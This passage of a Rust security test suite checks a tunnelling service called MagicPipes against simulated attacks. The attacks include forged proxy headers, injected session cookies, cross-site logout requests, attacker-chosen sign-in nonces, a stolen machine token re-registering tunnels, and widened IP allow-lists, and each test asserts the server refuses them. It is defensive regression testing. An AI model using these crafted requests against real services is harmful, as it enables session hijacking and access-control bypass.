#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn pages_magicpipes_serves_on_tunnel_hosts_send_hsts() {
    tunnel_host_pages(true).await;
}

async fn tunnel_host_pages(hsts: bool) {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(labelled("wiki")).await;
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let p = env.https_port;
    let mut wrong = Vec::new();
    let mgmt = raw(&env, &env.mgmt_host, env.mgmt_port, format!("GET /login HTTP/1.1\r\nHost: {}:{}\r\nConnection: close\r\n\r\n", env.mgmt_host, env.mgmt_port).as_bytes()).await;
    assert!(!header_values(&mgmt, "strict-transport-security").is_empty(), "the control: {mgmt:.300}");
    let pages = [
        ("the sign-in redirect", format!("GET / HTTP/1.1\r\nHost: {wiki}:{p}\r\nAccept: text/html\r\nConnection: close\r\n\r\n")),
        ("401", format!("GET / HTTP/1.1\r\nHost: {wiki}:{p}\r\nConnection: close\r\n\r\n")),
        ("the callback page", format!("GET /.magicpipes/callback HTTP/1.1\r\nHost: {wiki}:{p}\r\nConnection: close\r\n\r\n")),
        ("its script", format!("GET /.magicpipes/callback.js HTTP/1.1\r\nHost: {wiki}:{p}\r\nConnection: close\r\n\r\n")),
        ("the exchange", format!("POST /.magicpipes/callback HTTP/1.1\r\nHost: {wiki}:{p}\r\nContent-Length: 6\r\nConnection: close\r\n\r\ncode=x")),
        ("sign-out", format!("GET /.magicpipes/logout HTTP/1.1\r\nHost: {wiki}:{p}\r\nConnection: close\r\n\r\n")),
        ("an error page (421)", format!("GET / HTTP/1.1\r\nHost: nothing.{BASE}:{p}\r\nConnection: close\r\n\r\n")),
    ];
    for (what, request) in &pages {
        let text = raw(&env, &wiki, p, request.as_bytes()).await;
        if hsts && header_values(&text, "strict-transport-security").is_empty() {
            wrong.push(format!("{what} on a tunnel host has no Strict-Transport-Security ({})", text.lines().next().unwrap_or_default()));
        }
        for c in header_values(&text, "set-cookie") {
            if !(c.starts_with("__Host-") && c.contains("; Secure") && c.contains("Path=/") && cookie_domains(&c).is_empty()) {
                wrong.push(format!("{what} sets {c}"));
            }
        }
        if *what == "the callback page" {
            let csp = header_values(&text, "content-security-policy").join(" ");
            let ok = csp.contains("frame-ancestors 'none'")
                && header_values(&text, "referrer-policy") == ["no-referrer"]
                && header_values(&text, "cache-control") == ["no-store"];
            assert!(ok, "the callback page: {text:.600}");
        }
    }
    // Port 80.
    for host in [wiki.clone(), format!("nothing.{BASE}"), env.mgmt_host.clone()] {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let mut tcp = tokio::net::TcpStream::connect(("127.0.0.1", env.http_port)).await.unwrap();
        tcp.write_all(format!("GET /x?y=1 HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n").as_bytes()).await.unwrap();
        let mut out = Vec::new();
        let _ = tokio::time::timeout(Duration::from_secs(10), tcp.read_to_end(&mut out)).await;
        let text = String::from_utf8_lossy(&out);
        let location = header_values(&text, "location");
        if statuses(&text) != [308] || location != [format!("https://{host}:{p}/x?y=1")] {
            wrong.push(format!("port 80 for {host}: {text:.200}"));
        }
    }
    assert_eq!(app.seen().len(), 0);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-021, ISO-B3, L09. Only the tunnel's own page signs its visitor out: `/.magicpipes/logout`
/// clears the tunnel cookie for a `POST` the browser marks as coming from the tunnel's own origin
/// (`Sec-Fetch-Site: same-origin`), or from a client that isn't a browser (no such header).
/// Anything else (another method, a sibling tunnel's page, another site, a navigation from
/// elsewhere) changes nothing. (This replaces `a_sibling_can_sign_a_visitor_out_of_a_tunnel`, which
/// pinned what happens today, at the auditor's request.) The controls: the cookie works before,
/// and the two allowed requests clear it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn only_the_tunnels_own_page_signs_its_visitor_out() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(labelled("wiki")).await;
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let carol = tunnel_cookie(&env, &wiki, &cast.carol.cookie).await.unwrap();
    assert_eq!(env.tunnel_get(&wiki, "/", &carol, false).await.status, StatusCode::OK, "the control");
    let p = env.https_port;
    let logout = |method: &str, headers: &str| {
        let (env, wiki, carol) = (&env, wiki.clone(), carol.clone());
        let request = format!("{method} /.magicpipes/logout HTTP/1.1\r\nHost: {wiki}:{p}\r\nCookie: {carol}\r\n{headers}Content-Length: 0\r\nConnection: close\r\n\r\n");
        async move {
            let text = raw(env, &wiki, p, request.as_bytes()).await;
            let cleared = header_values(&text, "set-cookie").iter().any(|c| c.starts_with("__Host-mp_tunnel=;") && c.contains("Max-Age=0"));
            (cleared, text)
        }
    };
    let sibling = format!("Origin: https://evil.{BASE}\r\nSec-Fetch-Site: same-site\r\nSec-Fetch-Mode: no-cors\r\n");
    let elsewhere = "Origin: https://evil.example\r\nSec-Fetch-Site: cross-site\r\nSec-Fetch-Mode: no-cors\r\n";
    let navigation = "Sec-Fetch-Site: same-site\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Dest: document\r\nAccept: text/html\r\n";
    let own = format!("Origin: https://{wiki}:{p}\r\nSec-Fetch-Site: same-origin\r\nSec-Fetch-Mode: cors\r\n");
    let mut wrong = Vec::new();
    let refused: Vec<(String, &str, String)> = vec![
        ("a sibling's GET".into(), "GET", sibling.clone()),
        ("a sibling's POST".into(), "POST", sibling.clone()),
        ("a sibling's PUT".into(), "PUT", sibling.clone()),
        ("a sibling's DELETE".into(), "DELETE", sibling.clone()),
        ("another site's POST".into(), "POST", elsewhere.into()),
        ("a link from a sibling (a GET navigation)".into(), "GET", navigation.into()),
        ("a GET from its own page".into(), "GET", own.clone()),
        ("a DELETE from its own page".into(), "DELETE", own.clone()),
    ];
    for (what, method, headers) in &refused {
        let (cleared, text) = logout(method, headers).await;
        if cleared {
            wrong.push(format!("{what} signed Carol out ({})", text.lines().next().unwrap_or_default()));
        }
    }
    for (what, headers) in [("its own page's POST", own.clone()), ("a POST from a client that isn't a browser", String::new())] {
        let (cleared, text) = logout("POST", &headers).await;
        assert!(cleared, "the control: {what} signs out: {text:.300}");
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-019, ISO-I5, ISO-B4, ISO-B5. An application can't set MagicPipes' own cookies on its
/// tunnel's host: a `Set-Cookie` from it for `__Host-mp_tunnel`, a sign-in state
/// `__Host-mp_state_<nonce>` (which a public application could leave for when its name turns
/// private), or the management host's `__Host-mp_session`, never reaches the client, on a public
/// tunnel and a private one. The control: the application's own cookie does.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_application_cannot_set_magicpipes_own_cookies() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let set = [
        "__Host-mp_tunnel=t~us_alice~HOST~-~1~9999999999~0; Path=/; Secure; HttpOnly; SameSite=Lax",
        "__Host-mp_tunnel=; Path=/; Secure; Max-Age=0",
        "__Host-mp_state_appnonce0123456789abcdef=1; Path=/; Secure; HttpOnly; Max-Age=31536000",
        "__Host-mp_session=x; Path=/; Secure",
        "theirs=1; Path=/; Secure",
    ];
    let app = EvilApp::start(std::sync::Arc::new(move |_: &Seen| {
        let headers: Vec<(&str, &str)> = set.iter().map(|c| ("Set-Cookie", *c)).collect();
        Reply::Bytes(respond(200, &headers, "ok"))
    }))
    .await;
    let site = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let carol = tunnel_cookie(&env, &wiki, &cast.carol.cookie).await.unwrap();
    let p = env.https_port;
    let mut wrong = Vec::new();
    for (host, cookie) in [(&site, String::new()), (&wiki, format!("Cookie: {carol}\r\n"))] {
        let text = raw(&env, host, p, format!("GET / HTTP/1.1\r\nHost: {host}:{p}\r\n{cookie}Connection: close\r\n\r\n").as_bytes()).await;
        assert_eq!(statuses(&text), [200], "{host}: {text:.300}");
        let sent = header_values(&text, "set-cookie");
        assert!(sent.iter().any(|c| c.starts_with("theirs=1")), "the control: {host}'s app sets its own cookie: {sent:?}");
        for c in sent.iter().filter(|c| c.starts_with("__Host-mp_")) {
            wrong.push(format!("{host}'s app set {c}"));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-019, SEC-012 (step 2 of T02-R-1), ISO-I2. Only a sign-in the tunnel host started can finish:
/// a state cookie for a nonce the server never handed out (set by a page's script, or an
/// application's `Set-Cookie`, with any value) doesn't redeem a code issued for that nonce. Carol's
/// browser holds `__Host-mp_state_<N>=1` for an N an attacker chose, is sent to `/auth/tunnel`
/// with `state=N`, and the code comes back to a page the attacker controls. The control: the
/// state cookie the tunnel host set itself, in its sign-in redirect, works.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_sign_in_state_the_server_did_not_make_is_refused() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(labelled("wiki")).await;
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let own = tunnel_cookie(&env, &wiki, &cast.carol.cookie).await;
    assert!(own.is_ok(), "the control: a sign-in the tunnel host started works");
    let mut wrong = Vec::new();
    for (n, value) in [("attackernonce0123456789", "1"), ("attackernonce0123456780", "anything"), ("attackernonce0123456781", "")] {
        let r = env.ui(&format!("/auth/tunnel?host={wiki}&state={n}&return=/"), Some(&cast.carol.cookie), None).await;
        let fragment = r.location.as_deref().and_then(|l| l.split_once('#')).map(|(_, f)| f.to_string()).unwrap_or_else(|| panic!("no code: {} {}", r.status, r.html));
        let done = env.tunnel_post(&wiki, "/.magicpipes/callback", &format!("__Host-mp_state_{n}={value}"), &fragment).await;
        if done.status != StatusCode::UNAUTHORIZED || done.cookie("__Host-mp_tunnel").is_some() {
            wrong.push(format!("a state cookie the server never made, with the value {value:?}: {} {}", done.status, done.body));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-020, ISO-I4. Beyond `Forwarded`, `X-Real-IP` and `X-Forwarded-For`, a client that isn't a
/// trusted proxy can't tell an application which port, path prefix, server or address it asked
/// for: `X-Forwarded-Port`, `-Prefix`, `-Server`, `-Scheme`, `-Ssl`, `X-Original-URL`,
/// `X-Rewrite-URL` and `X-Original-Host` arrive only as the server sets them, or not at all, on a
/// request and an upgrade. The control: the client's own `X-Theirs` arrives.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_client_cannot_say_which_port_prefix_or_address_it_asked_for() {
    let env = Env::new(Tls::DevCa).await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(with_upgrades("site")).await;
    let site = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
    let p = env.https_port;
    let forged = [
        ("X-Forwarded-Port", "1"),
        ("X-Forwarded-Prefix", "/evil"),
        ("X-Forwarded-Server", "evil.example"),
        ("X-Forwarded-Scheme", "http"),
        ("X-Forwarded-Ssl", "off"),
        ("X-Original-URL", "/admin"),
        ("X-Rewrite-URL", "/admin"),
        ("X-Original-Host", "evil.example"),
    ];
    let lines: String = forged.iter().map(|(k, v)| format!("{k}: {v}\r\n")).chain(["X-Theirs: 1\r\n".to_string()]).collect();
    raw(&env, &site, p, format!("GET /pooled HTTP/1.1\r\nHost: {site}:{p}\r\n{lines}Connection: close\r\n\r\n").as_bytes()).await;
    let (_ws, head) = raw_head(&env, &site, p, upgrade_request(&site, p, "/ws", "", &lines).as_bytes()).await;
    assert!(head.starts_with("HTTP/1.1 101"), "{head}");
    let seen: Vec<Seen> = app.seen().into_iter().filter(|s| s.path != "/").collect();
    assert_eq!(seen.len(), 2, "{:?}", app.paths());
    let mut wrong = Vec::new();
    for s in &seen {
        assert_eq!(s.all("x-theirs"), ["1"], "the control");
        for (k, v) in forged {
            if s.all(k).contains(&v) {
                wrong.push(format!("{}: {k}: {v} reached the app", s.path));
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// Alice's private `wiki`, then a thief with a copy of laptop-a's token removes it and registers
/// `wiki` again as public, serving `thief_port`. Returns the old id and the thief's answers.
async fn remove_then_add_public(env: &Env, cast: &Cast, alice_port: u16, thief_port: u16) -> (String, String, Rpc, magicpipes_core::proto::Response, Option<magicpipes_core::proto::Response>, HostileAgent) {
    let wiki = cast.add(env, &cast.laptop_a, &[&alice_port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await;
    let host = hostname(wiki["public_url"].as_str().unwrap());
    assert_eq!(env.tunnel_get(&host, "/", "", false).await.status, StatusCode::UNAUTHORIZED, "the control: Eve is kept out");
    let id = wiki["id"].as_str().unwrap().to_string();
    let thief = HostileAgent::connect(env, &cast.laptop_a.token, Hello::instance("thiefthiefthiefthiefthie")).await.unwrap();
    let unregister = Rpc::Unregister { id: id.clone() };
    let removed = thief.rpc(&unregister).await;
    let register = Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http("wiki") });
    let added = if outcome(&removed) == "ok" { Some(thief.rpc(&register).await) } else { None };
    if let Some(magicpipes_core::proto::Response::Tunnel(t)) = &added {
        thief.serve(&t.id, thief_port);
    }
    (id, host, unregister, removed, added, thief)
}

/// SEC-007, LR-04, ISO-C1, S5. What an agent does to its machine's tunnels is in the audit log: a
/// thief with a copy of laptop-a's token removes Alice's private `wiki` and registers `wiki`
/// again. Alice and administrators can read that both happened, and from where. Since the name is
/// held (SEC-007's other half, `a_private_name_stays_private_through_remove_and_add`), the public
/// registration is refused, so the tunnel whose creation is looked for is the private one the
/// thief can still make.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_agents_removals_and_new_tunnels_are_in_the_audit_log() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (alice, thief_app) = (CountingApp::start("alice-wiki").await, CountingApp::start("thief").await);
    let (id, host, _, removed, added, thief) = remove_then_add_public(&env, &cast, alice.port, thief_app.port).await;
    assert_eq!(outcome(&removed), "ok", "the control: an agent removes its own tunnel");
    assert_eq!(added.as_ref().map(outcome).as_deref(), Some("public_not_allowed"), "the name is held as private");
    let new_id = info(thief.rpc(&Rpc::Register(private("wiki", &[]))).await).id;
    let (_, v) = env.api("GET", "/api/v1/audit?limit=1000", Some(&cast.admin)).await;
    let entries = v["entries"].as_array().unwrap();
    let about = |needle: &str| entries.iter().filter(|e| [&e["resource"], &e["detail"]].iter().any(|f| f.as_str().unwrap_or_default().contains(needle))).cloned().collect::<Vec<Value>>();
    let removal = about(&id);
    let creation: Vec<Value> = about(&new_id).into_iter().chain(about(&host)).filter(|e| !e["action"].as_str().unwrap_or_default().starts_with("tunnel.sign_in")).collect();
    assert!(
        !removal.is_empty() && !creation.is_empty(),
        "the audit log says nothing of the removal of {id} ({removal:?}) or of the new tunnel {new_id} at {host} ({creation:?})"
    );
}

/// SEC-007, ISO-C1, S5. A hostname Alice's colleagues trust as private doesn't answer the public
/// because someone holding a copy of her machine's token removed the tunnel and added it again as
/// public: a removed tunnel's name is held for whoever had it, and one that was private comes
/// back only as private (the owner's decision 6 of 2026-12-03). The control: the thief's removal
/// of the machine's own tunnel works.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_private_name_stays_private_through_remove_and_add() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (alice, thief_app) = (CountingApp::start("alice-wiki").await, CountingApp::start("thief").await);
    let (_, host, _, removed, added, _thief) = remove_then_add_public(&env, &cast, alice.port, thief_app.port).await;
    assert_eq!(outcome(&removed), "ok", "the control");
    let eve = env.tunnel_get(&host, "/", "", false).await;
    assert!(
        !eve.status.is_success() && thief_app.hits() == 0,
        "after remove and add ({:?}), Eve gets {} {:?} at {host}, which Alice's colleagues know as private",
        added.as_ref().map(outcome),
        eve.status,
        eve.body
    );
}

/// SEC-007 and SEC-012's remainder (the owner's decision 6): a removed tunnel's name is held for
/// whoever had it. Alice removes her public `blog`; Mallory's machine asks for the name and is
/// refused as for a name in use, learning nothing of who had it; Alice's other machine takes it
/// again (the hold is the person's, not the machine's) and removes it; an administrator finds it
/// in the list with who it is kept for, on the page and in the API; a member reads neither and
/// can't release it; once the administrator releases it, Mallory's machine takes it. The
/// controls: the name was Alice's, and the same request from Mallory succeeds after the release.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_removed_name_is_kept_for_whoever_had_it_until_an_administrator_releases_it() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let alice = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::default()).await.unwrap();
    let mallory = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::default()).await.unwrap();
    let public = |name: &str| Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http(name) });
    let blog = info(alice.rpc(&public("blog")).await);
    assert_eq!(outcome(&alice.rpc(&Rpc::Unregister { id: blog.id }).await), "ok", "the control: Alice removes her tunnel");

    let refused = mallory.rpc(&public("blog")).await;
    let mut wrong = Vec::new();
    if outcome(&refused) != "name_taken" {
        wrong.push(format!("Mallory's machine asked for the name Alice just removed: {refused:?}"));
    }
    let said = format!("{refused:?}");
    if [cast.alice.email.as_str(), cast.alice.id.as_str(), cast.laptop_a.id.as_str(), cast.laptop_a.name].iter().any(|who| said.contains(who)) {
        wrong.push(format!("the refusal names who had it: {said}"));
    }
    // Alice's second machine: the name is kept for her, whichever machine had it.
    let token = machine_token(&env, &cast.admin, &cast.alice.id, "desktop-a").await;
    let desktop = HostileAgent::connect(&env, &token, Hello::default()).await.unwrap();
    match desktop.rpc(&public("blog")).await {
        magicpipes_core::proto::Response::Tunnel(t) => assert_eq!(outcome(&desktop.rpc(&Rpc::Unregister { id: t.id }).await), "ok"),
        other => wrong.push(format!("Alice's other machine couldn't take her name again: {other:?}")),
    }

    let (s, list) = env.api("GET", "/api/v1/held-names", Some(&cast.admin)).await;
    let held = list["held_names"].as_array().and_then(|l| l.iter().find(|h| h["name"] == "blog").cloned()).unwrap_or_default();
    if s != StatusCode::OK || held["holder_email"] != cast.alice.email.as_str() || held["was_private"] != false || held["held_until"].as_str().is_none_or(str::is_empty) {
        wrong.push(format!("the administrator's list doesn't say blog is kept for Alice: {s} {list}"));
    }
    let page = env.ui("/tunnels/released", Some(&cast.root.cookie), None).await;
    let text = visible_text(&page.html);
    if page.status != StatusCode::OK || !text.contains("blog") || !text.contains(&cast.alice.email) {
        wrong.push(format!("the page of removed names doesn't show blog and who it is kept for: {} {text}", page.status));
    }
    let front = env.ui("/tunnels", Some(&cast.root.cookie), None).await;
    if !front.html.contains(r#"href="/tunnels/released""#) {
        wrong.push("the administrator's Tunnels page doesn't lead to the removed names".to_string());
    }
    if env.ui("/tunnels", Some(&cast.mallory.cookie), None).await.html.contains("/tunnels/released") {
        wrong.push("a member's Tunnels page leads to the removed names".to_string());
    }
    for (who, api) in [("Mallory", &cast.mallory.api), ("Alice", &cast.alice.api)] {
        let (read, _) = env.api("GET", "/api/v1/held-names", Some(api)).await;
        let (released, _) = env.api("DELETE", "/api/v1/held-names/blog", Some(api)).await;
        if read != StatusCode::FORBIDDEN || released != StatusCode::FORBIDDEN {
            wrong.push(format!("{who}, a member, read the held names ({read}) or released one ({released})"));
        }
    }
    assert_eq!(outcome(&mallory.rpc(&public("blog")).await), "name_taken", "the name is still held after members tried to release it");

    let done = env.ui("/tunnels/released", Some(&cast.root.cookie), Some(&[("csrf", &page.csrf()), ("name", "blog")])).await;
    assert!(done.location.as_deref().is_some_and(|l| l.contains("done=")), "releasing from the page: {} {:?} {}", done.status, done.location, done.html);
    let after = mallory.rpc(&public("blog")).await;
    assert_eq!(outcome(&after), "tunnel", "the control: once released, anyone takes the name");
    let (_, v) = env.api("GET", "/api/v1/audit?limit=1000", Some(&cast.admin)).await;
    if !v["entries"].as_array().unwrap().iter().any(|e| e["action"] == "name.release" && e["resource"] == "blog") {
        wrong.push("the audit log doesn't say the name was released".to_string());
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));

    // For a look in a browser: `MP_SAVE_PAGE=<dir>` saves the page with nothing kept
    // (`released-none.html`), then with names of every sort (`released.html`) and the Tunnels
    // page that leads to it (`tunnels.html`).
    if let Ok(dir) = std::env::var("MP_SAVE_PAGE") {
        let save = |file: &str, html: &str| std::fs::write(std::path::Path::new(&dir).join(file), html).unwrap();
        let mine = info(mallory.rpc(&public("blog")).await);
        save("released-none.html", &env.ui("/tunnels/released", Some(&cast.root.cookie), None).await.html);
        mallory.rpc(&Rpc::Unregister { id: mine.id }).await;
        let service = HostileAgent::connect(&env, &cast.svc_1.token, Hello::default()).await.unwrap();
        let gone = HostileAgent::connect(&env, &machine_token(&env, &cast.admin, &cast.bob.id, "bobs-old-laptop").await, Hello::default()).await.unwrap();
        let longest = "the-longest-name-a-tunnel-may-have-forty";
        let sorts: [(&HostileAgent, &str, bool); 7] = [(&alice, "wiki", true), (&alice, longest, true), (&service, "deploy-preview", false), (&service, "ci-artifacts", true), (&gone, "notes", false), (&desktop, "grafana", true), (&desktop, "uptime", false)];
        for (agent, name, is_private) in sorts {
            let request = if is_private { Rpc::Register(private(name, &[])) } else { public(name) };
            let t = info(agent.rpc(&request).await);
            agent.rpc(&Rpc::Unregister { id: t.id }).await;
        }
        for i in 0..12 {
            let t = info(alice.rpc(&public(&format!("pr-{}", 4100 + i))).await);
            alice.rpc(&Rpc::Unregister { id: t.id }).await;
        }
        let (_, agents) = env.api("GET", "/api/v1/agents", Some(&cast.admin)).await;
        let old = agents["agents"].as_array().unwrap().iter().find(|a| a["name"] == "bobs-old-laptop").unwrap()["id"].as_str().unwrap().to_string();
        env.api("DELETE", &format!("/api/v1/agents/{old}"), Some(&cast.admin)).await;
        env.api("DELETE", &format!("/api/v1/agents/{}", cast.svc_1.id), Some(&cast.admin)).await;
        save("released.html", &env.ui("/tunnels/released", Some(&cast.root.cookie), None).await.html);
        save("tunnels.html", &env.ui("/tunnels", Some(&cast.root.cookie), None).await.html);
    }
}

/// SEC-007 (the owner's decision 6), the legitimate way round: Alice's private `wiki` is removed,
/// and its name comes back as private for her at once, but as public only after an administrator
/// releases the name. Released, a private name is as free as any: the thief's request from
/// `a_private_name_stays_private_through_remove_and_add` then succeeds, which is why releasing is
/// an administrator's act and not the machine's.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_held_private_name_comes_back_private_or_once_released_as_anything() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let alice = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::default()).await.unwrap();
    let public = Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http("wiki") });
    let wiki = info(alice.rpc(&Rpc::Register(private("wiki", &[TEAM_A]))).await);
    // In place it was refused before (SEC-003), and the refusal now says what else to do.
    let in_place = alice.rpc(&Rpc::Register(RegisterTunnel { id: Some(wiki.id.clone()), visibility: Some(Visibility::Public), ..hostile::http("wiki") })).await;
    assert_eq!(outcome(&in_place), "public_not_allowed", "the control (SEC-003)");
    assert!(format!("{in_place:?}").contains("administrator"), "the refusal should say an administrator releases the name: {in_place:?}");
    assert_eq!(outcome(&alice.rpc(&Rpc::Unregister { id: wiki.id }).await), "ok");
    assert_eq!(outcome(&alice.rpc(&public).await), "public_not_allowed", "removed and added again as public");
    let again = info(alice.rpc(&Rpc::Register(private("wiki", &[TEAM_A]))).await);
    assert_eq!(again.visibility, Some(Visibility::Private), "the control: it comes back as private for her");
    assert_eq!(outcome(&alice.rpc(&Rpc::Unregister { id: again.id }).await), "ok");
    let (_, list) = env.api("GET", "/api/v1/held-names", Some(&cast.admin)).await;
    assert!(list["held_names"].as_array().unwrap().iter().any(|h| h["name"] == "wiki" && h["was_private"] == true), "{list}");
    let (s, _) = env.api("DELETE", "/api/v1/held-names/wiki", Some(&cast.admin)).await;
    assert_eq!(s, StatusCode::NO_CONTENT);
    let (s, _) = env.api("DELETE", "/api/v1/held-names/wiki", Some(&cast.admin)).await;
    assert_eq!(s, StatusCode::NOT_FOUND, "released twice");
    assert_eq!(outcome(&alice.rpc(&public).await), "tunnel", "the control: released by an administrator, the name may be public");
}

/// SEC-008, ISO-C2, S5, EXC-01's edge. A copy of laptop-a's token re-registers Alice's public TCP
/// port, which only 10.0.0.0/8 may reach, with an empty allow-list. The port still refuses a client
/// outside the list. The control: it refused one before. (The unit test
/// `a_registration_never_empties_a_ports_allow_list` is the same at the control plane.)
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_registration_never_opens_a_ports_allow_list() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let echo = common::tcp_echo_app().await;
    let first = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance("aliceinstance0000000000a")).await.unwrap();
    let tcp = |id: Option<String>, allow: Vec<String>, visibility| RegisterTunnel {
        id,
        kind: magicpipes_core::proto::Kind::Tcp,
        target: "tcp://127.0.0.1:5432".into(),
        allow,
        visibility,
        ..hostile::http("db")
    };
    let t = info(first.rpc(&Rpc::Register(tcp(None, vec!["10.0.0.0/8".into()], Some(Visibility::Public)))).await);
    first.serve(&t.id, echo.port);
    let port = t.public_port.unwrap();
    assert_eq!(tcp_round_trip(port, b"hello").await, b"", "the control: 127.0.0.1 is outside the list");
    let r = first.rpc(&Rpc::Register(tcp(Some(t.id.clone()), vec![], None))).await;
    let got = tcp_round_trip(port, b"hello").await;
    assert_eq!(got, b"", "after {r:?}, a client outside the list reached the port");
}

/// SEC-008 (T02-R-2), ISO-C2, S5, EXC-01's edge. A copy of laptop-a's token re-registers Alice's
/// public TCP port, which only 10.0.0.0/8 may reach, with a list that names everyone, and with
/// lists that are merely wider than hers (one that adds the client's network). After each, a client
/// outside her list (127.0.0.1) is still cut off before anything reaches her application. The
/// control: it is cut off before, and a client the list names is let in.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_registration_never_widens_a_ports_allow_list() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let echo = common::tcp_echo_app().await;
    let thief = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance("aliceinstance0000000000a")).await.unwrap();
    let tcp = |id: Option<String>, allow: &[&str], visibility| RegisterTunnel {
        id,
        kind: magicpipes_core::proto::Kind::Tcp,
        target: "tcp://127.0.0.1:5432".into(),
        allow: allow.iter().map(|a| a.to_string()).collect(),
        visibility,
        ..hostile::http("db")
    };
    let t = info(thief.rpc(&Rpc::Register(tcp(None, &["10.0.0.0/8"], Some(Visibility::Public)))).await);
    thief.serve(&t.id, echo.port);
    let port = t.public_port.unwrap();
    assert_eq!(tcp_round_trip(port, b"hello").await, b"", "the control: 127.0.0.1 is outside the list");
    let mut wrong = Vec::new();
    let wider: [&[&str]; 4] = [&["0.0.0.0/0", "::/0"], &["0.0.0.0/0"], &["10.0.0.0/8", "127.0.0.0/8"], &["0.0.0.0/1", "64.0.0.0/2"]];
    for allow in wider {
        for visibility in [None, Some(Visibility::Public)] {
            let r = thief.rpc(&Rpc::Register(tcp(Some(t.id.clone()), allow, visibility))).await;
            if tcp_round_trip(port, b"hello").await == b"hello" {
                wrong.push(format!("{allow:?} ({visibility:?}, answered {}): a client outside Alice's list reached her port", outcome(&r)));
            }
            thief.rpc(&Rpc::Register(tcp(Some(t.id.clone()), &["10.0.0.0/8"], None))).await;
        }
    }
    // The control: a port whose list names the client lets its bytes through.
    let open = info(thief.rpc(&Rpc::Register(RegisterTunnel { name: Some("db2".into()), ..tcp(None, &["127.0.0.0/8"], Some(Visibility::Public)) })).await);
    thief.serve(&open.id, echo.port);
    assert_eq!(tcp_round_trip(open.public_port.unwrap(), b"hello").await, b"hello", "the control: a listed client gets through");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-009, ISO-I7. "Reset password" is how an account is taken back. An intruder who held Alice's
/// API token for a while added an SSH key and enrolled a machine of hers; after an administrator
/// resets her password, the key is gone and the machine no longer connects. (The SSH gateway's
/// half is T04's; here the key's presence is read from the API.) The controls: both worked before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "SEC-009: the strict reading, which the owner did not choose (decision 7): a reset keeps SSH keys and machines and lists them; see a_password_reset_lists_what_an_intruder_added_and_an_administrator_removes_it"]
async fn a_password_reset_ends_what_an_intruder_added() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (s, v) = env.api_json("POST", "/api/v1/ssh-keys", Some(&cast.alice.api), json!({ "name": "intruder", "public_key": ssh_public_key() })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let (s, v) = env.api_json("POST", "/api/v1/enrollments", Some(&cast.alice.api), json!({})).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let (s, v) = env.api_json("POST", "/api/v1/enroll", None, json!({ "enrollment_token": v["enrollment_token"], "agent_name": "laptop-x" })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let token = v["agent_token"].as_str().unwrap().to_string();
    {
        let x = HostileAgent::connect(&env, &token, Hello::default()).await.expect("the control: laptop-x connects");
        assert_eq!(outcome(&x.rpc(&Rpc::Register(private("xwiki", &[]))).await), "tunnel", "the control: it publishes as Alice");
    }
    let (s, v) = env.api("POST", &format!("/api/v1/users/{}/password", cast.alice.id), Some(&cast.root.api)).await;
